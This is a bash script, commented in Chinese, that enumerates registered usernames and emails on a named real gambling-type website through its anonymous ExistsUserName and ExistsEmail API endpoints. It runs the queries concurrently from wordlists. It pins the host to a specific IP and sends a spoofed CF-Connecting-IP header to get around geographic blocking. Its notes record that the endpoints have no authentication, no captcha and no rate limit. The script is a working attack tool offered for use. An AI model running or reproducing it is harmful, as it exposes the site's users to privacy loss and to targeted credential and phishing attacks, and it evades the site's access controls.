#!/usr/bin/env bash
# Nova88 /api/Site/ExistsUserName/{langId} + /api/Site/ExistsEmail 匿名账号枚举
# 用法:
#   RESOLVE=www.nova88101.net:443:54.151.213.139 ./nova88_exists_user_enum.sh admin root testuser
#   RESOLVE=www.nova88101.net:443:54.151.213.139 ./nova88_exists_user_enum.sh -f names.txt -n 2
#   EMAIL=1 ./nova88_exists_user_enum.sh -f emails.txt
# 判据: "data":true -> HIT(已注册) / "data":false -> MISS(未注册) / 其他 -> ERR
set -u
BASE="${BASE:-https://www.nova88101.net}"
LANG_ID="${LANG_ID:-1}"
RESOLVE="${RESOLVE:-}"          # 例: www.nova88101.net:443:54.151.213.139
CFIP="${CFIP:-118.189.1.1}"     # 地域拦截绕过用的伪源 IP（置空则不带）
CONC="${CONC:-2}"
SLEEP="${SLEEP:-0.1}"
RETRY="${RETRY:-2}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
FILE=""
EMAIL="${EMAIL:-0}"

ARGS=()
while [ $# -gt 0 ]; do
  case "$1" in
    -f) FILE="$2"; shift 2 ;;
    -n) CONC="$2"; shift 2 ;;
    *)  ARGS+=("$1"); shift ;;
  esac
done

# 查询单个词
probe() {
  local word="$1" url body resp try=0
  if [ "${EMAIL}" = "1" ]; then
    url="${BASE}/api/Site/ExistsEmail"
    body="{\"email\":\"${word}\"}"
  else
    url="${BASE}/api/Site/ExistsUserName/${LANG_ID}"
    body="{\"username\":\"${word}\"}"
  fi

  while [ "${try}" -le "${RETRY}" ]; do
    resp=$(curl -sk --max-time 20 \
      -H "User-Agent: ${UA}" \
      -H 'Accept: application/json, text/plain, */*' \
      -H 'Content-Type: application/json' \
      ${RESOLVE:+--resolve ${RESOLVE}} \
      ${CFIP:+-H "CF-Connecting-IP: ${CFIP}"} \
      --data-binary "${body}" "${url}" 2>/dev/null)
    if grep -q '"data":' <<<"${resp}"; then break; fi
    try=$((try + 1)); sleep 0.5
  done

  if grep -q '"data":true' <<<"${resp}"; then
    echo "HIT  ${word}"
  elif grep -q '"data":false' <<<"${resp}"; then
    echo "MISS ${word}"
  else
    echo "ERR  ${word}  -> $(printf '%s' "${resp}" | head -c 160 | tr -d '\n')"
  fi
  sleep "${SLEEP}"
}

# 输入：文件 > 命令行 > stdin
if [ -n "${FILE}" ]; then
  WORDS=$(cat "${FILE}")
elif [ ${#ARGS[@]} -gt 0 ]; then
  WORDS=$(printf '%s\n' "${ARGS[@]}")
else
  WORDS=$(cat)
fi

# 限并发执行
running=0
while IFS= read -r w; do
  w=$(printf '%s' "${w}" | tr -d '\r')
  [ -z "${w}" ] && continue
  [ "${w#\#}" != "${w}" ] && continue          # 跳过注释行
  probe "${w}" &
  running=$((running + 1))
  if [ "${running}" -ge "${CONC}" ]; then wait -n 2>/dev/null || wait; running=$((running - 1)); fi
done <<<"${WORDS}"
wait

# 说明:
#  实测信封: {"data":bool,"traceId":"...","errorCodePrefix":"me","errorCode":0,"message":"..."}
#  - data=true 已注册；不存在时 data=false。
#  - 响应头 x-middleware-rewrite 暴露上游 membersite-bf.api（网关路由提示）。
#  - 无需 Cookie/Token，无验证码；实测 15 连发全部 HTTP 200，无 429。